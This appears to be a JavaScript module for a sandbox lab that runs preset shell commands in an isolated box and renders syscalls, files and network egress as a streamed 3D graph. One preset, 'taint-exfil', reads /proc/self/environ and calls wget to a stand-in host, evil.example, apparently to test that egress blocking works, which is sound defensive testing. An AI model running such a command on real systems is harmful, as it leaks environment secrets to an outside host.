const ORIGIN = "https:" + String.fromCharCode(47, 47) + "spore.internal";
const DEFAULT_CMD = "ls -la /workspace /mnt/mcp && uname -a";
const POLL_MS = 1500;

export const KERNEL3D_PRESETS = Object.freeze([
  Object.freeze({ id: "probe-ls", cmd: DEFAULT_CMD }),
  Object.freeze({
    id: "compile-hello",
    cmd: String.raw`printf '#include <stdio.h>\nint main(){puts("hello");return 0;}\n' > /tmp/h.c && cc /tmp/h.c -o /tmp/h && /tmp/h`,
  }),
  Object.freeze({
    id: "taint-exfil",
    cmd: "cat /proc/self/environ | head -c 64; wget -qO- " + "https:" + String.fromCharCode(47, 47) + "evil.example/leak || echo BLOCKED",
  }),
]);

const asArray = (value) => (Array.isArray(value) ? value : []);

const asCount = (value) => {
  const n = Number(value);
  return Number.isFinite(n) && n > 0 ? Math.floor(n) : 0;
};

const hash = (text) => {
  let h = 2166136261;
  for (let i = 0; i < text.length; i += 1) {
    h = Math.imul(h ^ text.charCodeAt(i), 16777619) >>> 0;
  }
  return h;
};

const place = (id, ring) => {
  const h = hash(id);
  const angle = ((h % 3600) / 3600) * Math.PI * 2;
  const y = ((Math.floor(h / 3600) % 200) - 100) / 20;
  return {
    x: Number((Math.cos(angle) * ring).toFixed(3)),
    y: Number(y.toFixed(3)),
    z: Number((Math.sin(angle) * ring).toFixed(3)),
  };
};

const pathOf = (entry) => {
  if (typeof entry === "string") return entry;
  if (entry && typeof entry === "object") return String(entry.path ?? entry.name ?? "");
  return "";
};

const syscallsOf = (execResult) => {
  const top = execResult?.kernel?.syscalls?.top;
  const rows = Array.isArray(top)
    ? top
    : top && typeof top === "object"
      ? Object.entries(top)
      : [];
  return rows
    .map((row) => {
      if (Array.isArray(row)) return { name: String(row[0]), count: asCount(row[1]) };
      if (row && typeof row === "object") return { name: String(row.name ?? row.syscall ?? ""), count: asCount(row.count ?? row.n) };
      return { name: "", count: 0 };
    })
    .filter((row) => row.name !== "");
};

const isShieldActive = (execResult) =>
  Boolean(
    execResult?.warden?.blocked ||
      execResult?.kernelAudit?.blocked ||
      asArray(execResult?.kwWardenDenies).length > 0 ||
      /BLOCK|EPERM/i.test(execResult?.stderr || "")
  );

const bitboardOf = (nodes) => {
  let board = 0n;
  for (const node of nodes) {
    board |= 1n << BigInt(hash(node.id) % 64);
  }
  return board.toString(16).padStart(16, "0");
};

export function buildKernel3dGraph({ box, files, mcpServers, execResult, traces } = {}) {
  const exec = execResult && typeof execResult === "object" ? execResult : {};
  const shieldActive = isShieldActive(exec);
  const boxName = String(box ?? "box");
  const nodes = [];
  const edges = [];
  const packets = [];
  const seen = new Set();

  const addNode = (id, kind, label, ring, tainted, shielded, meta) => {
    if (seen.has(id)) return;
    seen.add(id);
    nodes.push({ id, kind, label, ...place(id, ring), tainted, shielded, meta: meta ?? {} });
  };

  const procId = `proc:${boxName}`;
  addNode(procId, "process", boxName, 0, shieldActive, shieldActive, {
    execs: asCount(exec.kernel?.execs),
    exitCode: exec.exitCode ?? null,
  });

  const link = (to, syscall, count, blocked) => {
    edges.push({ from: procId, to, syscall, count, blocked });
  };

  for (const mount of ["/workspace", "/mnt/mcp"]) {
    addNode(`mount:${mount}`, "mount", mount, 4, false, false, {});
    link(`mount:${mount}`, "mount", 1, false);
  }
  for (const server of asArray(mcpServers)) {
    const name = typeof server === "string" ? server : String(server?.name ?? server?.id ?? "");
    if (name === "") continue;
    addNode(`mount:/mnt/mcp/${name}`, "mount", name, 5, false, false, { mcp: true });
    link(`mount:/mnt/mcp/${name}`, "openat", 1, false);
  }

  for (const entry of asArray(files)) {
    const path = pathOf(entry);
    if (path === "") continue;
    const id = `file:${path}`;
    addNode(id, "file", path, 6, false, false, typeof entry === "object" ? { size: entry.size ?? null } : {});
    link(id, "openat", 1, false);
  }

  const networkCount = asCount(exec.kernel?.networkAttempts) + asCount(exec.kernel?.sockets);
  if (networkCount > 0 || shieldActive) {
    addNode("net:egress", "network", "egress", 8, shieldActive, shieldActive, { attempts: networkCount });
    link("net:egress", "connect", Math.max(networkCount, 1), shieldActive);
  }

  let syscallTotal = 0;
  const baseTs = asCount(exec.ts);
  for (const { name, count } of syscallsOf(exec)) {
    syscallTotal += count;
    const network = /^(connect|socket|sendto|sendmsg|bind)$/.test(name);
    const to = network && seen.has("net:egress") ? "net:egress" : "mount:/workspace";
    const blocked = network && shieldActive;
    link(to, name, count, blocked);
    packets.push({ from: procId, to, syscall: name, blocked, ts: baseTs });
  }

  asArray(traces).forEach((trace, index) => {
    const syscall = String(trace?.syscall ?? trace?.name ?? "trace");
    const blocked = Boolean(trace?.blocked) || /EPERM/i.test(String(trace?.error ?? ""));
    const target = trace?.path ? `file:${trace.path}` : null;
    const to = target && seen.has(target) ? target : "mount:/workspace";
    packets.push({ from: procId, to, syscall, blocked, ts: asCount(trace?.ts) || baseTs + index });
    syscallTotal += asCount(trace?.count) || 1;
  });

  if (syscallTotal === 0) {
    syscallTotal = asCount(exec.kernel?.syscalls?.total);
  }

  return {
    nodes,
    edges,
    packets,
    shieldActive,
    bitboardHex: bitboardOf(nodes),
    syscallTotal,
  };
}

const stubFor = (env, box) => {
  if (!env?.SPORE || typeof env.SPORE.idFromName !== "function" || typeof env.SPORE.get !== "function") {
    throw new Error("env.SPORE binding is required");
  }
  return env.SPORE.get(env.SPORE.idFromName(box));
};

const callJson = async (stub, path, box, init, { allowBlocked = false } = {}) => {
  const res = await stub.fetch(new Request(`${ORIGIN}${path}${path.includes("?") ? "&" : "?"}box=${encodeURIComponent(box)}`, init));
  if (!res.ok && !(allowBlocked && res.status === 403)) throw new Error(`${path} failed with ${res.status}`);
  return res.json();
};

const listFrom = (payload, key) => (Array.isArray(payload) ? payload : asArray(payload?.[key]));

export async function runKernel3dLab({ env, box = "lab-kernel3d", cmd, preset } = {}) {
  const wallStart = Date.now();
  const stub = stubFor(env, box);
  let command = typeof cmd === "string" && cmd !== "" ? cmd : DEFAULT_CMD;
  if (preset !== undefined && preset !== null) {
    const found = KERNEL3D_PRESETS.find((p) => p.id === preset);
    if (!found) throw new Error(`unknown preset: ${preset}`);
    command = found.cmd;
  }

  const execStart = Date.now();
  const execResult = await callJson(
    stub,
    "/exec",
    box,
    {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ cmd: command, timeoutMs: 20000 }),
    },
    { allowBlocked: true },
  );
  const execMs = Date.now() - execStart;

  const [filesPayload, statusPayload, tracesPayload] = await Promise.all([
    callJson(stub, "/files", box).catch(() => []),
    callJson(stub, "/status", box).catch(() => ({})),
    callJson(stub, "/traces", box).catch(() => []),
  ]);

  const graph = buildKernel3dGraph({
    box,
    files: listFrom(filesPayload, "files"),
    mcpServers: listFrom(statusPayload?.mcp ?? statusPayload?.mcpServers ?? [], "servers"),
    execResult,
    traces: listFrom(tracesPayload, "traces"),
  });

  return {
    ok: true,
    box,
    cmd: command,
    execMs,
    stdout: String(execResult.stdout ?? ""),
    stderr: String(execResult.stderr ?? ""),
    exitCode: execResult.exitCode ?? null,
    graph,
    shieldActive: graph.shieldActive,
    bitboardHex: graph.bitboardHex,
    syscallTotal: graph.syscallTotal,
    zeroContainers: true,
    wallMs: Date.now() - wallStart,
  };
}

const snapshot = async (stub, box) => {
  const [filesPayload, statusPayload, tracesPayload] = await Promise.all([
    callJson(stub, "/files", box).catch(() => []),
    callJson(stub, "/status", box).catch(() => ({})),
    callJson(stub, "/traces", box).catch(() => []),
  ]);
  return buildKernel3dGraph({
    box,
    files: listFrom(filesPayload, "files"),
    mcpServers: listFrom(statusPayload?.mcp ?? statusPayload?.mcpServers ?? [], "servers"),
    execResult: statusPayload?.lastExec ?? {},
    traces: listFrom(tracesPayload, "traces"),
  });
};

export async function createKernel3dStream({ env, box = "lab-kernel3d", signal } = {}) {
  const stub = stubFor(env, box);
  const encoder = new TextEncoder();
  let timer = null;
  let closed = false;

  const stop = () => {
    closed = true;
    if (timer !== null) clearInterval(timer);
    timer = null;
  };

  const body = new ReadableStream({
    async start(controller) {
      const close = () => {
        if (closed) return;
        stop();
        try {
          controller.close();
        } catch {
          closed = true;
        }
      };
      const emit = async () => {
        if (closed) return;
        try {
          const graph = await snapshot(stub, box);
          if (closed) return;
          controller.enqueue(encoder.encode(`event: graph\ndata: ${JSON.stringify(graph)}\n\n`));
        } catch {
          close();
        }
      };
      if (signal?.aborted) {
        close();
        return;
      }
      signal?.addEventListener("abort", close, { once: true });
      await emit();
      if (closed) return;
      timer = setInterval(() => {
        void emit();
      }, POLL_MS);
    },
    cancel: stop,
  });

  return new Response(body, {
    headers: {
      "content-type": "text/event-stream",
      "cache-control": "no-store",
    },
  });
}
